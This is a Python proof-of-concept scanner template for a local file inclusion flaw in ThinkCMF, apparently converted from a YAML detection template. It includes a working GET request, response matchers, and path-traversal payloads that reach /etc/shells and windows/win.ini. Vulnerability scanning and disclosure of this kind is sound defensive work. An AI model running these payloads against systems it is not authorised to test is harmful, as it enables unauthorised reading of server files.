# -*- coding: utf-8 -*-
# POC: ThinkCMF - Local File Inclusion  [severity: high]
# 源文件: 0xlfi3.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'thinkcmf-lfi',
 'info': {'name': 'ThinkCMF - Local File Inclusion',
          'author': '0x71rex',
          'severity': 'high',
          'description': 'ThinkCMF is vulnerable to local file inclusion.',
          'reference': ['https://www.freebuf.com/vuls/217586.html'],
          'classification': {'cvss-metrics': 'CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
                             'cvss-score': 7.5,
                             'cwe-id': 'CWE-22'},
          'metadata': {'max-request': 1,
                       'win-payload': '../../../../../../../../../../../../../../../../windows/win.ini',
                       'unix-payload': '../../../../../../../../../../../../../../../../etc/shells'},
          'tags': 'thinkcmf,lfi'},
 'http': [{'method': 'GET',
           'path': ['{{BaseURL}}/?a=display&templateFile=README.md'],
           'matchers-condition': 'and',
           'matchers': [{'type': 'word',
                         'words': ['# valid login shells',
                                   '/bin/sh',
                                   '/bin/ash',
                                   '/bin/bash',
                                   'ThinkCMF',
                                   '## README',
                                   '## UPDATE'],
                         'condition': 'and',
                         'part': 'body'}]}]}
